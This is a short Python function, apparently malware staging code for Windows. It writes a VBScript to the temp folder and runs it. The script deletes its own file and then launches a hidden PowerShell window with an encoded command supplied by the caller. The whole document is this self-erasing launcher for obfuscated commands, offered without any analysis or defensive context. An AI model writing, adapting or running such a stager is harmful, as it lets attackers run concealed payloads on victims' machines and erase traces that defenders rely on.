from pathlib import Path
import subprocess
import tempfile

def stage_relay(encoded_token):
    vbs = (
        'CreateObject("Scripting.FileSystemObject").DeleteFile WScript.ScriptFullName\r\n'
        'CreateObject("WScript.Shell").Run "powershell.exe -NoProfile -EncodedCommand ' + encoded_token + '", 0, 0'
    )
    blob = open('asset.bin', 'rb').read()
    if not blob:
        return
    relay = Path(tempfile.gettempdir()) / 'relay_task.vbs'
    with open(relay, 'w', encoding='utf-8') as handle:
        handle.write(vbs)
    subprocess.run(['wscript.exe', str(relay)], check=False)
